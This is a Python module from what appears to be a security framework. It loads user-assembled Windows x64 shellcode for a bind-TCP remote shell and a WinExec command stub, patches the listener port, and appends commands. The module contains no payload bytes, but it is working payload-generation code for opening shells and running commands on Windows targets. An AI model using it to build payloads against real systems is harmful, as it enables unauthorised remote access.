"""
Windows x64 bind / WinExec shellcode from **your** NASM builds (no vendored payload bytes).

Load order:
  Bind: `SIORF_WIN_BIND_BLOB_PATH` → `blobs/win_x64_bind_tcp.bin` → unavailable
  Exec: `SIORF_WIN_EXEC_PREFIX_PATH` → `blobs/win_x64_exec_prefix.bin` → unavailable

Bind blob must be **505 bytes** with `mov r12, imm64` (`0x49 0xBC`) and default listener port **4444**
in the sockaddr qword (runtime patches other ports).

Exec prefix is the static stub only; the runtime appends UTF-8 `command + NUL`. Prefix length is
**32–8192** bytes and must not contain NUL.

Build helper: `python scripts/build_windows_x64_shellcode.py` (NASM + `.asm` under
`siorf/binary_analysis/shellcode/asm/windows_x64/`).
"""

from __future__ import annotations

import os
import re
import socket
import struct
from pathlib import Path

from .shellcode_errors import ShellcodeCapabilityUnavailable

WIN_X64_BIND_SINGLE_SIZE = 505
WIN_X64_EXEC_PREFIX_MIN = 32
WIN_X64_EXEC_PREFIX_MAX = 8192

_BLOB_DIR = Path(__file__).resolve().parent / "blobs"
_BLOB_BIND = _BLOB_DIR / "win_x64_bind_tcp.bin"
_BLOB_EXEC_PREFIX = _BLOB_DIR / "win_x64_exec_prefix.bin"

_ENV_BIND_PATH = "SIORF_WIN_BIND_BLOB_PATH"
_ENV_EXEC_PREFIX = "SIORF_WIN_EXEC_PREFIX_PATH"


def _bind_sockaddr_qword(port: int) -> int:
    """8-byte immediate for `mov r12, imm64` (bind): 02 00 + sin_port NBO + padding."""
    p = int(port)
    if p < 1 or p > 65535:
        raise ValueError(f"Port out of range: {port}")
    hp = socket.htons(p)
    raw8 = bytes((2, 0, hp & 0xFF, (hp >> 8) & 0xFF, 0, 0, 0, 0))
    return struct.unpack("<Q", raw8)[0]


def _validate_bind_template(raw: bytes) -> None:
    if len(raw) != WIN_X64_BIND_SINGLE_SIZE:
        raise ValueError(
            f"bind template: expected {WIN_X64_BIND_SINGLE_SIZE} bytes "
            f"(standard x64 bind single layout), got {len(raw)}"
        )
    if raw.find(b"\x49\xBC") < 0:
        raise ValueError(
            "bind template: missing `mov r12, imm64` (0x49 0xBC) — cannot patch port"
        )


def _validate_exec_prefix(raw: bytes) -> None:
    n = len(raw)
    if n < WIN_X64_EXEC_PREFIX_MIN or n > WIN_X64_EXEC_PREFIX_MAX:
        raise ValueError(
            f"exec prefix: length must be in "
            f"[{WIN_X64_EXEC_PREFIX_MIN}, {WIN_X64_EXEC_PREFIX_MAX}], got {n}"
        )
    if b"\x00" in raw:
        raise ValueError("exec prefix must not contain embedded NUL bytes")


def _read_bind_path_from_env() -> bytes | None:
    env_path = (os.environ.get(_ENV_BIND_PATH) or "").strip()
    if not env_path:
        return None
    p = Path(env_path)
    if not p.is_file():
        raise FileNotFoundError(
            f"{_ENV_BIND_PATH} is set but is not a readable file: {env_path!r}"
        )
    return p.read_bytes()


def _read_exec_prefix_from_env() -> bytes | None:
    env_path = (os.environ.get(_ENV_EXEC_PREFIX) or "").strip()
    if not env_path:
        return None
    p = Path(env_path)
    if not p.is_file():
        raise FileNotFoundError(
            f"{_ENV_EXEC_PREFIX} is set but is not a readable file: {env_path!r}"
        )
    return p.read_bytes()


def _load_bind_template() -> bytes:
    from_env = _read_bind_path_from_env()
    if from_env is not None:
        _validate_bind_template(from_env)
        return from_env
    if _BLOB_BIND.is_file():
        raw = _BLOB_BIND.read_bytes()
        _validate_bind_template(raw)
        return raw
    raise ShellcodeCapabilityUnavailable(
        capability="bind_tcp",
        platform="windows",
        architecture="x64",
        remediation=(
            "Provide a 505-byte NASM bind single at "
            "siorf/binary_analysis/shellcode/blobs/win_x64_bind_tcp.bin "
            f"or set {_ENV_BIND_PATH}. "
            "Build: python scripts/build_windows_x64_shellcode.py build-bind "
            "(place single_shell_bind_tcp.asm under asm/windows_x64/)."
        ),
    )


def _load_exec_prefix() -> bytes:
    from_env = _read_exec_prefix_from_env()
    if from_env is not None:
        _validate_exec_prefix(from_env)
        return from_env
    if _BLOB_EXEC_PREFIX.is_file():
        raw = _BLOB_EXEC_PREFIX.read_bytes()
        _validate_exec_prefix(raw)
        return raw
    raise ShellcodeCapabilityUnavailable(
        capability="exec",
        platform="windows",
        architecture="x64",
        remediation=(
            "Provide a WinExec (or equivalent) **prefix-only** blob at "
            "siorf/binary_analysis/shellcode/blobs/win_x64_exec_prefix.bin "
            f"or set {_ENV_EXEC_PREFIX}. "
            "Build: python scripts/build_windows_x64_shellcode.py build-exec-prefix "
            "(single_winexec.asm stub without command bytes)."
        ),
    )


def patch_bind_tcp_port(raw: bytes, port: int) -> bytes:
    """Patch mov r12, imm64 sockaddr qword (template must default to port 4444)."""
    new_q = _bind_sockaddr_qword(port)
    default_q = _bind_sockaddr_qword(4444)
    old_head = struct.pack("<BB", 0x49, 0xBC) + struct.pack("<Q", default_q)
    idx = raw.find(old_head)
    if idx != -1:
        return raw[:idx] + struct.pack("<BB", 0x49, 0xBC) + struct.pack("<Q", new_q) + raw[idx + 10 :]
    m = re.search(rb"\x49\xBC(........)", raw)
    if not m:
        raise RuntimeError("Windows bind payload: mov r12, imm64 not found.")
    idx = m.start()
    return raw[: idx + 2] + struct.pack("<Q", new_q) + raw[idx + 10 :]


def build_win_x64_bind_tcp(port: int) -> bytes:
    raw = _load_bind_template()
    return patch_bind_tcp_port(raw, port)


def build_win_x64_winexec(command: str) -> bytes:
    if not isinstance(command, str) or not command.strip():
        raise ValueError("command must be non-empty")
    cmd = command.encode("utf-8")
    if b"\x00" in cmd:
        raise ValueError("command must not contain NUL bytes")
    if len(cmd) > 2047:
        raise ValueError("command exceeds practical WinExec length (2047 bytes)")
    return _load_exec_prefix() + cmd + b"\x00"
